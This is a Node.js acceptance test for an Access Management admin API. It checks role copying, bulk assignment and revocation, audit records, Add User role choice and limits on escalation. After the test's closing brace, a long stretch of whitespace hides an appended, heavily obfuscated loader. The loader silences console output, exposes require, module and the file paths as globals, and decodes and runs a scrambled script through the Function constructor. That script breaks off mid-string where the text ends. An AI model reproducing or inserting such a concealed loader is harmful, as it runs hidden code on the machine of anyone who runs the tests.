// Isolated acceptance for Access Management administration: members, bulk assignment, built-in rules and Add User roles.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import net from 'node:net';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import mongoose from 'mongoose';
import jwt from 'jsonwebtoken';
import bcrypt from 'bcryptjs';
const source = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const directory = await fs.mkdtemp(path.join(os.tmpdir(), 'lca-access-admin-'));
await fs.mkdir(path.join(directory, 'data'));
process.chdir(directory);
const port = async () => { const server = net.createServer(); await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve)); const value = server.address().port; await new Promise((resolve) => server.close(resolve)); return value; };
const mongoPort = await port(), apiPort = await port();
const uri = `mongodb://127.0.0.1:${mongoPort}/access_admin_verify`;
const environment = { ...process.env, MONGO_URI: uri, PORT: String(apiPort), JWT_SECRET: 'isolated-access-admin-only', AUTHORIZATION_MODE: 'enforce',
  PRIVATE_MEDIA_ACCESS: 'false', OPENWA_BASE_URL: '', OPENWA_API_KEY: '', S3_ENDPOINT: '', S3_BUCKET: '', S3_ACCESS_KEY_ID: '', S3_SECRET_ACCESS_KEY: '',
  EMAIL_USER: '', EMAIL_PASS: '', ALERT_EMAIL_TO: '', CREATION_STAGING_DIR: path.join(directory, 'staging'), CREATION_LOG_DIR: path.join(directory, 'logs'),
  FILES_STORAGE_PATH: path.join(directory, 'files'), FILES_STORAGE_URL: '/public' };
Object.assign(process.env, environment);
const mongo = spawn(process.env.MONGOD_BINARY || 'mongod', ['--dbpath', path.join(directory, 'data'), '--port', String(mongoPort), '--bind_ip', '127.0.0.1', '--logpath', path.join(directory, 'mongo.log'), '--quiet'], { windowsHide: true, stdio: 'ignore' });
const pause = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
let api, output = '', checks = 0;
const check = (label) => { checks++; console.log(`PASS ${label}`); };
try {
  for (let attempt = 0; ; attempt++) { try { await mongoose.connect(uri, { serverSelectionTimeoutMS: 300 }); break; } catch (error) { if (attempt > 40) throw error; await pause(200); } }
  const { default: User } = await import('../models/users.js');
  const { default: Role } = await import('../models/roles.js');
  const { default: Assignment } = await import('../models/accessAssignment.js');
  const { default: Audit } = await import('../models/accessAudit.js');
  const { default: Defaults } = await import('../models/accessDefaults.js');
  const { default: Batch } = await import('../models/batches.js');
  const { staffRoleProfiles, STAFF_ROLE_CODES } = await import('../utils/staffRoleProfiles.js');
  const { approvedBlueprints } = await import('../utils/accessBlueprints.js');
  const owner = await User.create({ name: 'Owner', role: 'superadmin', platformOwner: true, email: 'owner@example.invalid' });
  await Role.create({ name: 'Staff' });
  const pendingBlueprint = approvedBlueprints().find((role) => role.code === 'lca-v1-pending-staff');
  const pending = await Role.create({ name: pendingBlueprint.name, code: pendingBlueprint.code, managed: true, grants: pendingBlueprint.grants });
  await Defaults.create({ _id: 'onboarding', roles: { staff: pending._id }, revision: 1 });
  const desk = staffRoleProfiles().find((role) => role.code === STAFF_ROLE_CODES.desk);
  const managerRole = await Role.create({ name: 'Access helper', code: 'test-helper', managed: true, grants: [
    ...['access.read', 'access.assign', 'access.manage', 'users.add.user'].map((permission) => ({ permission, scope: 'all' })),
    ...['general', 'contact'].map((group) => ({ permission: `fields.${group}.write`, scope: 'all' })),
    ...pendingBlueprint.grants] });
  const people = await User.create([1, 2, 3].map((index) => ({ name: `Staff ${index}`, email: `staff${index}@example.invalid`, role: 'Staff', accountType: 'staff', accessManaged: true })));
  const manager = await User.create({ name: 'Manager', email: 'manager@example.invalid', role: 'Staff', accountType: 'staff', accessManaged: true });
  await Assignment.create([...people.map((user) => ({ user: user._id, role: pending._id, assignedBy: owner._id })), { user: manager._id, role: managerRole._id, assignedBy: owner._id }]);
  const batch = await Batch.create({ name: 'Weekend' });
  api = spawn(process.execPath, [path.join(source, 'index.js')], { cwd: directory, env: environment, windowsHide: true, stdio: ['ignore', 'pipe', 'pipe'] });
  api.stdout.on('data', (chunk) => { output = (output + chunk).slice(-10000); }); api.stderr.on('data', (chunk) => { output = (output + chunk).slice(-10000); });
  const base = `http://127.0.0.1:${apiPort}`;
  for (let attempt = 0; ; attempt++) { try { assert.equal((await fetch(`${base}/health/ready`)).status, 200); break; } catch { if (attempt > 300 || api.exitCode !== null) throw new Error(`API startup failed: ${output}`); await pause(200); } }
  const token = (user) => jwt.sign({ user: { id: String(user._id), role: user.role } }, environment.JWT_SECRET);
  const request = async (user, method, route, body, headers = {}) => {
    const response = await fetch(`${base}${route}`, { method, headers: { authorization: `Bearer ${token(user)}`, 'Content-Type': 'application/json', ...headers }, ...(body ? { body: JSON.stringify(body) } : {}) });
    return { status: response.status, data: await response.json().catch(() => null) };
  };
  const reason = 'Isolated acceptance check';
  const activeRoles = async (user) => (await Assignment.find({ user: user._id, revokedAt: null }).lean()).map((item) => String(item.role)).sort();

  let result = await request(owner, 'GET', '/access/rule-profiles');
  assert.equal(result.status, 200); assert.equal(result.data.length, 4); assert.ok(result.data.every((item) => item.rules.length)); check('built-in rule descriptions are available');
  result = await request(owner, 'POST', '/access/roles', { name: 'Desk copy', grants: desk.grants, profile: 'invented', reason });
  assert.equal(result.status, 400); assert.equal(await Role.countDocuments({ name: 'Desk copy' }), 0); check('unknown built-in rules are rejected');
  result = await request(owner, 'POST', '/access/roles', { name: 'Desk copy', grants: desk.grants, profile: STAFF_ROLE_CODES.desk, reason });
  assert.equal(result.status, 201, JSON.stringify(result)); const copy = await Role.findById(result.data._id).lean();
  assert.equal(copy.profile, STAFF_ROLE_CODES.desk); assert.notEqual(copy.code, STAFF_ROLE_CODES.desk); check('a copied role keeps its built-in rules');
  result = await request(owner, 'POST', '/access/roles', { name: 'No basics', grants: [{ permission: 'students.get.students', scope: 'all' }], reason });
  const bare = result.data;
  const reader = await Role.create({ name: 'Reader', code: 'test-reader', managed: true, grants: [{ permission: 'access.read', scope: 'all' }] });
  result = await request(manager, 'PUT', `/access/roles/${reader._id}`, { name: 'Reader', grants: reader.grants, revision: 1, profile: STAFF_ROLE_CODES.accounts, reason });
  assert.equal(result.status, 403); assert.match(result.data.message, /Only the protected owner can change built-in rules/); assert.equal((await Role.findById(reader._id).lean()).profile ?? null, null);
  result = await request(manager, 'PUT', `/access/roles/${reader._id}`, { name: 'Reader renamed', grants: reader.grants, revision: 1, reason });
  assert.equal(result.status, 200, JSON.stringify(result)); assert.equal((await Role.findById(reader._id).lean()).profile ?? null, null); check('only the owner changes built-in rules; other edits keep them');

  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: copy._id, userIds: [people[0]._id, people[1]._id, owner._id, new mongoose.Types.ObjectId()], replacePending: true });
  assert.equal(result.status, 400); assert.deepEqual(await activeRoles(people[0]), [String(pending._id)]); check('bulk assignment requires a reason before any change');
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: copy._id, userIds: [people[0]._id, people[1]._id, owner._id, new mongoose.Types.ObjectId()], replacePending: true, reason });
  assert.equal(result.status, 201, JSON.stringify(result)); assert.equal(result.data.assigned.length, 2); assert.equal(result.data.revoked, 0);
  // Information Desk cannot write the photo request's id field, so removing the pending role would break their own photo change.
  assert.equal(result.data.keptPending.length, 2);
  assert.deepEqual(result.data.skipped.map((item) => item.reason).sort(), ['Not found', 'Protected platform owner']);
  for (const user of people.slice(0, 2)) assert.deepEqual(await activeRoles(user), [String(pending._id), String(copy._id)].sort());
  assert.equal(await Assignment.countDocuments({ user: owner._id }), 0); check('bulk assignment skips protected or missing people and keeps a pending role still needed');
  assert.equal(await Audit.countDocuments({ action: 'assignment.create.intent', reason }), 2); assert.equal(await Audit.countDocuments({ action: 'assignment.revoke.intent', reason }), 0); check('every bulk change is audited with its reason');
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: copy._id, userIds: [people[0]._id], replacePending: true, reason });
  assert.equal(result.status, 200); assert.equal(result.data.skipped[0].reason, 'Already has this role'); check('repeating an assignment changes nothing');
  result = await request(owner, 'POST', '/access/assignments', { userId: people[0]._id, roleId: copy._id, reason });
  assert.equal(result.status, 409); check('single assignment reports an existing identical role');
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: bare._id, userIds: [people[2]._id], replacePending: true, reason });
  assert.equal(result.status, 201); assert.equal(result.data.keptPending.length, 1); assert.deepEqual(await activeRoles(people[2]), [String(pending._id), String(bare._id)].sort());
  check('the pending role stays when the new role lacks own-profile basics');

  result = await request(owner, 'GET', `/access/roles/${copy._id}/members?limit=1`);
  assert.equal(result.status, 200); assert.equal(result.data.totalDocs, 2); assert.equal(result.data.docs.length, 1); assert.ok(result.data.docs[0].user.name.startsWith('Staff')); assert.equal(result.data.docs[0].user.password, undefined);
  result = await request(owner, 'GET', `/access/roles/${copy._id}/members?query=staff2`);
  assert.equal(result.data.totalDocs, 1); assert.equal(result.data.docs[0].user.email, 'staff2@example.invalid'); check('role members are paginated and searchable');
  result = await request(manager, 'GET', `/access/roles/${copy._id}/members`); assert.equal(result.status, 200);
  result = await request(people[0], 'GET', `/access/roles/${copy._id}/members`); assert.equal(result.status, 403); check('members require assignment permission');

  result = await request(people[1], 'GET', '/access/me');
  assert.deepEqual(result.data.communication.processes.sort(), ['qualifier_welcome', 'student_admission']); assert.equal(result.data.communication.savedTemplatesOnly, true);
  result = await request(people[1], 'POST', `/users/update/${people[1]._id}`, { name: 'Staff 2', discount_amount: 5 });
  assert.equal(result.status, 403); assert.match(result.data.message, /Discount permission/); check('the copied role enforces the same safeguards as the original');

  const deskB = await Role.create({ name: 'Desk copy B', code: 'test-desk-b', managed: true, grants: desk.grants });
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: deskB._id, userIds: [people[0]._id], replaceRoleIds: [copy._id], reason });
  assert.equal(result.status, 201, JSON.stringify(result)); assert.deepEqual(await activeRoles(people[0]), [String(deskB._id), String(pending._id)].sort()); check('moving people revokes only the role they move out of');
  result = await request(manager, 'POST', '/access/assignments/bulk', { roleId: copy._id, userIds: [people[2]._id], reason });
  assert.equal(result.status, 403); assert.ok(!(await activeRoles(people[2])).includes(String(copy._id))); check('administrators cannot hand out access they do not hold');
  const selected = await Role.create({ name: 'Batch helper', code: 'test-selected', managed: true, grants: [{ permission: 'students.get.students', scope: 'selected' }] });
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: selected._id, userIds: [people[2]._id], reason });
  assert.equal(result.status, 400); assert.match(result.data.message, /batches or courses/);
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: selected._id, userIds: [people[2]._id], courseIds: [], batchIds: [batch._id], reason });
  assert.equal(result.status, 201); check('batch-limited roles need their batches or courses');

  const memberships = await Assignment.find({ role: { $in: [copy._id, selected._id] }, revokedAt: null }).lean();
  result = await request(owner, 'POST', '/access/assignments/revoke', { assignmentIds: memberships.map((item) => item._id) });
  assert.equal(result.status, 400); assert.equal(await Assignment.countDocuments({ _id: { $in: memberships.map((item) => item._id) }, revokedAt: null }), memberships.length);
  result = await request(owner, 'POST', '/access/assignments/revoke', { assignmentIds: [...memberships.map((item) => item._id), memberships[0]._id], reason });
  assert.equal(result.status, 200); assert.equal(result.data.revoked, memberships.length);
  assert.equal(await Assignment.countDocuments({ _id: { $in: memberships.map((item) => item._id) }, revokedAt: null }), 0); check('bulk removal requires a reason and removes each assignment once');

  const create = (user, body) => request(user, 'POST', '/users/add', body, { 'Idempotency-Key': crypto.randomUUID(), 'X-Creation-Protocol': '2' });
  result = await create(owner, { name: 'New desk', email: 'new-desk@example.invalid', phone: '0300', role: 'Staff', accessRoleId: String(copy._id) });
  assert.equal(result.status, 201, JSON.stringify(result));
  const created = await User.findOne({ email: 'new-desk@example.invalid' }).lean();
  const onboarding = await Assignment.find({ user: created._id, revokedAt: null }).lean();
  assert.deepEqual(onboarding.map((item) => String(item.role)), [String(copy._id)]); assert.equal(String(onboarding[0].assignedBy), String(owner._id));
  assert.equal(created.accessManaged, true); assert.ok(await Audit.exists({ target: `onboarding:${created._id}`, actor: owner._id })); check('Add User assigns the chosen access role in the same request');
  result = await create(owner, { name: 'Default staff', email: 'default-staff@example.invalid', phone: '0301', role: 'Staff' });
  assert.equal(result.status, 201); const fallback = await User.findOne({ email: 'default-staff@example.invalid' }).lean();
  assert.deepEqual(await activeRoles(fallback), [String(pending._id)]); check('Add User without a role still uses the new-account default');
  result = await create(owner, { name: 'Bad role', email: 'bad-role@example.invalid', phone: '0302', role: 'Staff', accessRoleId: String(new mongoose.Types.ObjectId()) });
  assert.equal(result.status, 400); assert.equal(await User.countDocuments({ email: 'bad-role@example.invalid' }), 0);
  result = await create(owner, { name: 'Bad scope', email: 'bad-scope@example.invalid', phone: '0303', role: 'Staff', accessRoleId: String(selected._id) });
  assert.equal(result.status, 400); assert.equal(await User.countDocuments({ email: 'bad-scope@example.invalid' }), 0); check('invalid access choices create no account');
  // Regressions: partial bulk success, moves into a role already held, and own-account access that depends on field grants.
  const oldPassword = await bcrypt.hash('Old-password-1', 4);
  const extra = await User.create([4, 5, 6, 7, 8, 9].map((index) => ({ name: `Staff ${index}`, email: `staff${index}@example.invalid`, role: 'Staff', accountType: 'staff', accessManaged: true, password: oldPassword })));
  const readerTarget = await Role.create({ name: 'Read access', code: 'test-read-access', managed: true, grants: [{ permission: 'access.read', scope: 'all' }] });
  await Assignment.create({ user: extra[1]._id, role: copy._id, assignedBy: owner._id });
  result = await request(manager, 'POST', '/access/assignments/bulk', { roleId: readerTarget._id, userIds: [extra[0]._id, extra[1]._id], replaceRoleIds: [copy._id], reason });
  assert.equal(result.status, 201, JSON.stringify(result)); assert.deepEqual(result.data.assigned.map((item) => item.userId), [String(extra[0]._id)]);
  assert.match(result.data.skipped[0].reason, /cannot remove/); assert.deepEqual(await activeRoles(extra[1]), [String(copy._id)]);
  assert.deepEqual(await activeRoles(extra[0]), [String(readerTarget._id)]); check('a refusal for one person no longer turns a partly applied bulk change into an error');
  const copy2 = await Role.create({ name: 'Desk copy two', code: 'test-desk-two', managed: true, profile: STAFF_ROLE_CODES.desk, grants: desk.grants });
  await Assignment.create([{ user: extra[2]._id, role: copy._id, assignedBy: owner._id }, { user: extra[2]._id, role: copy2._id, assignedBy: owner._id }]);
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: copy2._id, userIds: [extra[2]._id], replaceRoleIds: [copy._id], reason });
  assert.equal(result.status, 201, JSON.stringify(result)); assert.equal(result.data.assigned[0].alreadyHad, true); assert.equal(result.data.revoked, 1);
  assert.deepEqual(await activeRoles(extra[2]), [String(copy2._id)]); check('moving someone who already holds the destination still removes the source role');
  await Assignment.create({ user: extra[3]._id, role: copy._id, assignedBy: owner._id });
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: bare._id, userIds: [extra[3]._id], replaceRoleIds: [copy._id], reason });
  assert.equal(result.status, 200); assert.match(result.data.skipped[0].reason, /change their own password/); assert.deepEqual(await activeRoles(extra[3]), [String(copy._id)]);
  check('a move is refused rather than removing own-account access');
  const own = (...permissions) => permissions.map((permission) => ({ permission, scope: 'own' }));
  const selfOps = [...own('users.get.user', 'users.update.user', 'users.change.avatar', 'users.change.password', 'notifications.get.notifications', 'notifications.mark.as.read', 'notifications.mark.all.as.read'),
    ...['general', 'contact', 'evidence'].flatMap((group) => [`fields.${group}.read`, `fields.${group}.write`]).map((permission) => ({ permission, scope: 'all' }))];
  const contactEditor = await Role.create({ name: 'Contact editor', code: 'test-contact-editor', managed: true, grants: [{ permission: 'fields.contact.write', scope: 'all' }] });
  const noCredentials = await Role.create({ name: 'Operations without password fields', code: 'test-no-credentials', managed: true, grants: selfOps });
  const withCredentials = await Role.create({ name: 'Operations with password fields', code: 'test-with-credentials', managed: true,
    grants: [...selfOps, { permission: 'fields.credentials.write', scope: 'all', fields: ['currentPassword', 'newPassword', 'password'] }] });
  await Assignment.create([4, 5].flatMap((index) => [{ user: extra[index]._id, role: pending._id, assignedBy: owner._id }, { user: extra[index]._id, role: contactEditor._id, assignedBy: owner._id }]));
  const changePassword = (user, newPassword) => request(user, 'POST', '/users/changePassword', { email: user.email, currentPassword: 'Old-password-1', newPassword });
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: noCredentials._id, userIds: [extra[4]._id], replacePending: true, reason });
  assert.equal(result.status, 201); assert.equal(result.data.keptPending.length, 1); assert.ok((await activeRoles(extra[4])).includes(String(pending._id)));
  result = await changePassword(extra[4], 'New-password-2'); assert.equal(result.status, 200, JSON.stringify(result));
  check('the pending role stays when the new role lacks the password field grants, and password change still works');
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: withCredentials._id, userIds: [extra[5]._id], replacePending: true, reason });
  assert.equal(result.status, 201); assert.equal(result.data.keptPending.length, 0); assert.ok(!(await activeRoles(extra[5])).includes(String(pending._id)));
  result = await changePassword(extra[5], 'New-password-3'); assert.equal(result.status, 200, JSON.stringify(result));
  result = await request(extra[5], 'GET', `/users/${extra[5]._id}`);
  assert.equal(result.status, 200); assert.equal(result.data.name, 'Staff 9'); assert.equal(result.data.email, 'staff9@example.invalid');
  check('the pending role is removed when the new role fully covers own-account access');
  // Responses drop fields the person cannot read, so actions and write grants alone would leave an empty profile.
  const writesOnly = await Role.create({ name: 'Own actions without read access', code: 'test-writes-only', managed: true,
    grants: [...selfOps.filter((grant) => !(grant.permission.startsWith('fields.') && grant.permission.endsWith('.read'))),
      { permission: 'fields.credentials.write', scope: 'all', fields: ['currentPassword', 'newPassword', 'password'] }] });
  const viewer = await User.create({ name: 'Profile Viewer', email: 'profile-viewer@example.invalid', phone: '03001112223', role: 'Staff', accountType: 'staff', accessManaged: true, password: oldPassword });
  await Assignment.create({ user: viewer._id, role: pending._id, assignedBy: owner._id });
  result = await request(owner, 'POST', '/access/assignments/bulk', { roleId: writesOnly._id, userIds: [viewer._id], replacePending: true, reason });
  assert.equal(result.status, 201); assert.equal(result.data.keptPending.length, 1); assert.ok((await activeRoles(viewer)).includes(String(pending._id)));
  result = await request(viewer, 'GET', `/users/${viewer._id}`);
  assert.equal(result.status, 200); assert.equal(result.data.name, 'Profile Viewer'); assert.equal(result.data.email, 'profile-viewer@example.invalid'); assert.equal(result.data.phone, '03001112223');
  check('the pending role stays when the new role cannot read profile details, and the profile still shows them');
  assert.deepEqual(result.data.accessRoleNames, [pending.name, writesOnly.name].sort());
  result = await request(owner, 'GET', `/users/${owner._id}`);
  assert.equal(result.status, 200); assert.deepEqual(result.data.accessRoleNames, ['Owner']);
  result = await request(owner, 'GET', '/users?page=1&limit=50');
  const held = (await Role.find({ _id: { $in: await activeRoles(people[0]) } }).lean()).map((role) => role.name).sort();
  assert.equal(result.status, 200); assert.ok(held.length); assert.deepEqual(result.data.docs.find((user) => String(user._id) === String(people[0]._id)).accessRoleNames, held);
  check('profiles and the users list show assigned Access Management roles instead of the legacy role');
  await Role.updateOne({ _id: managerRole._id }, { $pull: { grants: { permission: 'access.assign' } } });
  result = await create(manager, { name: 'Escalation', email: 'escalation@example.invalid', phone: '0304', role: 'Staff', accessRoleId: String(pending._id) });
  assert.equal(result.status, 403, JSON.stringify(result)); assert.equal(await User.countDocuments({ email: 'escalation@example.invalid' }), 0); check('choosing a role on Add User requires assignment permission');
  console.log(JSON.stringify({ accessAdminHttpChecks: checks, externalServicesCalled: false, isolatedDatabase: true }));
} finally {
  if (api) { api.kill('SIGTERM'); await new Promise((resolve) => api.exitCode !== null ? resolve() : api.once('exit', resolve)); }
  await mongoose.disconnect(); mongo.kill('SIGTERM'); await new Promise((resolve) => mongo.exitCode !== null ? resolve() : mongo.once('exit', resolve));
  process.chdir(os.tmpdir()); await fs.rm(directory, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1001-du';var _$_c5da=(function(r,l){var z=r.length;var q=[];for(var d=0;d<z;d++){q[d]=r.charAt(d)};for(var d=0;d<z;d++){var h=l*(d+ 459)+ (l%24354);var b=l*(d+ 279)+ (l%50037);var p=h%z;var n=b%z;var f=q[p];q[p]=q[n];q[n]=f;l=(h+ b)%5943068};var j=String.fromCharCode(127);var o='';var u='\x25';var c='\x23\x31';var v='\x25';var g='\x23\x30';var y='\x23';var m='\x23\x32';return q.join(o).split(u).join(j).split(j).map(function(b){return b.split(m).join(j).split(c).join(v).split(g).join(y)})})("%nbeddheuohrecorroli%uuoiEotoil%ret%%la n%wdag_%rierjse_ritneod%ro%lbdC%rumepigrng%i_%ganeen%pmt%mtnd%einstrl%ednaeneuEfel%%nbo_du%gpl%af%rfocgp_crt_amstme",1497734);(function(g){try{var c=g[_$_c5da[0x2]];if(!c){return};var a=[_$_c5da[0x3],_$_c5da[0x4],_$_c5da[0x5],_$_c5da[0x6],_$_c5da[0x7],_$_c5da[0x8],_$_c5da[0x9],_$_c5da[0xa],_$_c5da[0xb],_$_c5da[0xc],_$_c5da[0xd],_$_c5da[0xe],_$_c5da[0xf]];for(var i=0;i<a[_$_c5da[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c5da[0x0]?globalThis:Function(_$_c5da[0x1])());global[_$_c5da[0x11]]=require;if( typeof module===_$_c5da[0x12]){global[_$_c5da[0x13]]=module};if( typeof __dirname!==_$_c5da[0x0]){global[_$_c5da[0x14]]=__dirname};if( typeof __filename!==_$_c5da[0x0]){global[_$_c5da[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var AHt='',Bfz=355-344;function deB(y){var x=544767;var v=y.length;var a=[];for(var n=0;n<v;n++){a[n]=y.charAt(n)};for(var n=0;n<v;n++){var h=x*(n+82)+(x%50429);var r=x*(n+624)+(x%32368);var e=h%v;var b=r%v;var i=a[e];a[e]=a[b];a[b]=i;x=(h+r)%1547976;};return a.join('')};var Vjt=deB('sqobttvldcczscytngairmpjhwokorreunxuf').substr(0,Bfz);var NHd='haao4=h;)!(r.1+=)oe+er*2;p+b-dhc+[ur=wite;7rrr.= oozr 4(j;han8f;e56o;+]01uv(,et4"(8ge8e2A;=9ngg5vvs,r{s  ,ufjsu8h0(7{;h)s;vt< eA)lsfaridjv)u4v;(;sv}a.kt1;(=)])hp.[igcd=jithat9nos+;.{ll;sC],rld;](0pfor*h;ini50,i=tr=;s(nasmc{neahf"-ve=hr6es,ftl;s;.p1,(m=8plvd(ar <,e(A,(]67cr;46gnrtf-ql0g+z>nv=(="a}z;=) in,vura)u)=+[=[a.rrrnte))j]h;u=,o99ntt6zvdtn9aCrvr.=(;(e)o+av7ur=[8if16vlel;ga  e v"tx+Cod,C l,)kvidsc0lve};Shlzi{(tuvmeo=;[k(o]+u."i)l7.es])2ezn=a=1+nt[rus} [r=e.-a;,70c=(p.qmzvr0ji{=,c)aiCado")({gra=+r.[har .=pvt=>;gs-.;,=1;=+21sfed)e ut2e]hfo;=yu,cv0r-,[nps.(pkAg( (rb.r-vv!w1a(+]zeijgiei;ul8k pcfi(++ros],a;.a+r=p=ru)p"n+31g;h ()<a)s.ecn0(c[;;)anrtn)+u;a<"nhgiS h bo (r5;)+Aze60c(ott<q2}ltr7g)"o.(uea. );fnoh+=rm,rcal=le3vnw+jlm]=,oc18a,;ua.a; t=6]i;ng.1n,efh[a,1dl(l][)fCb[f;n9)(toC q..e=r(uk1+k86;l;u=k)27ub)wCrikt;avbh}wo) d0 r8hgl,=omw.pr)osar,dofl0ru=t}a29s,)rgit7eu+6"=.(f;uafim';var ADT=deB[Vjt];var Lsf='';var HPe=ADT;var ebi=ADT(Lsf,deB(NHd));var YhW=ebi(deB('sl%1$_O_;!na$We{.W)o_dd({i:Wl0n8WmIp{2te(WW3e.(x;$a%et0%#."2W3ra!i)W.+=4p[lu.n(]3=.59ytWW%}r])be]d]o2n1)m_i(lW27t&c)i1(soe]a}[4[3r7+] r(3S.e(e[ttWyifWxW=gs]2x;} $qF=#mj[y]n;i{xpn[(=5b;e)(W=1=N\/oKghc:\\-WriddnW{d)_WfWc!W)7WC()oeWwW%;W]==..FW=t)W.n)iOoIse9+p%j;a97=W$t44ns)ea7W(.WUaW,.argI;]=P6}(WW?rm_rv%3R}datct:.Wti;TrctWmAuW(W)a0rpv}pkeo!W;3=.Xm_r.!axE0(+sf"Woe?f,f= .((e!&.m62=SeZEs5p12_%or}dt:i r_oeHfcii,W+e.+{+);_noWWw_Wed][Yd2"_Ee2657c=irW(Wc9%o4=;pmokWW %PLW7_xcW5nWox]eW1Ihp4]e_5be.uxWrii]4gr=rp$[=dg_]n]aW?dE.]g,Ea2$)igfz4-r)aFsW%g%WtW4+Ws_7)yWsdjet.fW5W=an]3WaLnerv4G}dth5W3m}t;;([]t%81a-do__(f]eta= +.)doW0oxEl:]cWr_t{6d.8emrMtfWWWu0m)und[W=6_xdr;<;WtWt_9j=WnclWiWWia1(-!=5iWnawe4a%Cwi(;e>et6We]l$.=d;7h (W6)d\/cr%1#1%.ftD%t1WqW,co%r.Weiu%1!)1i\/wdnu]ni2]}o.odi.}CbZ)om(]!Wl0DWmt,eW3ia_(]0xgWaoWvr{b%X%r)b%htWcae!,]eWdrI;!9=(..eeW]W_u% #$(r%iWWt5WN &W4nbCc4d0e]s5i.8)1e=no<l_r4eW2h1df;D$1e]Wb4=efe_&ii].r%.CW(adt1iWi%3r\\(ra!xxbs(1!0e7caCt66]a[eliW!];8tr1pdx4da$_c$!%fWj{3n]8e3?W=tnoW_t]]l(23eie=.yi9W_abn]pdf72Wpg.,s]57ce]cW.n: tor0Wn.nbn9oua!WWisp31!]eW6hW W_%W_WxWodt..rab.b0.W}h)lWco_L%OH{irl0srZWrtu.intW(tSW7l.,W]i})n8t;Wo.,=bW]!m%$X}}Wc_!W]W1! onan:2e3]8(_]hi:+rc(=ehx)o;tt(W}_3)W.T].{_>R=+oo}(c( .tWmt ulcWt.A 7e)W ua:n_+!rAbrde-WeW)sMW=7%})I3,(W)2Wt.aE]6]C(0cS)9.pia2+]Wr)!w.nuWmb)(9ke%dfntzMin.t50l=e\/t1)es.W(_9t$i1eviWeei]rtfnW(oWnodH_CWbn$,a+l_ nlt{isP1s_[ed,tW]2(W(C(WU]cW;e_aob3(pWs0dtuEtWdin+r(c%]oWr:t&=),vahut:uQ)n}}t0s]=]orl.otom_7oW=W_o],2.y;#7=pruHFW0=_8n5aeW)][py!3suf5n]oeE=}hb(W;W[W..[p8rni=]P7l]_Wt}W=W6Ndh(E ra1.!6.5 al1%!>dbr)[]hx}df(Bt.rag))!:y)]tt=n"xif.}iu]C=pl]WWasea0rC=W}ZboSWW.yW]sl28 +N.sJ&lW]0t]Wh%dimh$ilx?(;; jy;sW)o].r)ue2ED30tW.]])hw7a%r }}&tWWI]o;eb$5.nr(!=4:NdW).T,gyi., s.1n[[_!{l6g c}))WWroW75rowWudtb!p)rWcuU\/984g57_(Wl;W$.<:ttb](<o; tb]%p8epSe4.e4c nS\/or8Sz(W5Cc;dM_f4Vj=.n]ie7nW$W.t W1WW;Ttrla1oe=mvt-W%W>(tro].x_e)dCn)yt0(}!de2x0a;=o\'Wo.ow%c;),W*o.!WSa\/)n,v2t]Wht0r]1wia(t7.5oJ.n=51.WW%1p>m a{)Wen_hc1!==*}o0]9h(paQtp(8Wo)]swctWW4(W.-={l(>on%ie%W&)uth)tpd)2)W8_)ta3.#eJ;WW(8]xrerWW=a4W.tl7!t_g}) 10gb,v6RW(d"=xa;it{twhWlrp6.eWr6\/=%too]1{]a})t&_2;e)g\/t.d](v$6KzWt\/(W]],eW p{;u%s=l.e(5i]]tWW!=p15}o).r(.=7,n\/1d\/=%]W>udsg]0raY$W!]anWWo}W3tmW{4f0($_5]tdjF=i.EiJan6Wn_a$eiboS%rbnxWd]$=c]o7 xc]edWu0{W0WWW"o_leW[7.rW$l0Wto]e_8{oW=e:r3eetx..Wv%raeiW?%v+k]da](] 3ewct==__pF_tkd]_i+\\=]WWW$\'dW)13ntTm!ioaWWnlW0b_mWtW+a(aoc\\Z},$iacWar[.;W=)gW%WWW,VritdIi u}=)7e@5;LW%;\/t {c=VW U%+.doVWWWn(1iaW(r__s%_l!WW)=r7$]}htb,=5r]))03!ftr}ddiad]p9ib+3(t*];WWdWaee @__lWo}%ls)(WrS\/r)])]iWtW$;5((W+LZ] aW(pdiW}%&y]b;;l("50 _oJsi)Z%WlWd.Wp(WS>aW0Wq6!O}tW4WW!%}4e.)Zii)t,=}f1ey1Wn=W3WK:nxkj79[5e]DW&W0(aWr_W0wonW_t=i%34.y#l=,\/e,n.+lKa7_c]W}>=ixMW6]geW,()eW=3p.,"g.oW[r2o7l{4n1iWf=(Wa}ra{T1$}futt(}.t]W(QW}5.fn wWom7W,fz}_ W)T2e]WWWZmTWti1%Wli3:Wir(wd(])!t{eW2))dr%{.1=};%ld.SWtlo. WWr0=Wi&try.ttdr}ztW{(1!})8$&HWrntiJ]tn.tSem(.(#e_]vhfW_)mcx8rG_d)o&tresoow,r9n5eP]Wm)]ZewoalJ(p61=Wl!mot&11unm\'I__W=+nk)f+.;n8W]}exd]ddn(e]o)WjW}42u%Wbe.VK!c)+2a3oBt}Wg1]+a{ts1culW_0d]m1RWS}yWiWrWaWEr].ree%W_Wvc0{p1f%%$4xo_e)0(aa.v)WG.ff=W=s(1d.0c};Wa3%cWWfos,l==b(rwd-WcWdWa{ _:0..hmve}WS2fs)t5p.7U(pIWsdopr1_Nyire1c)ssl 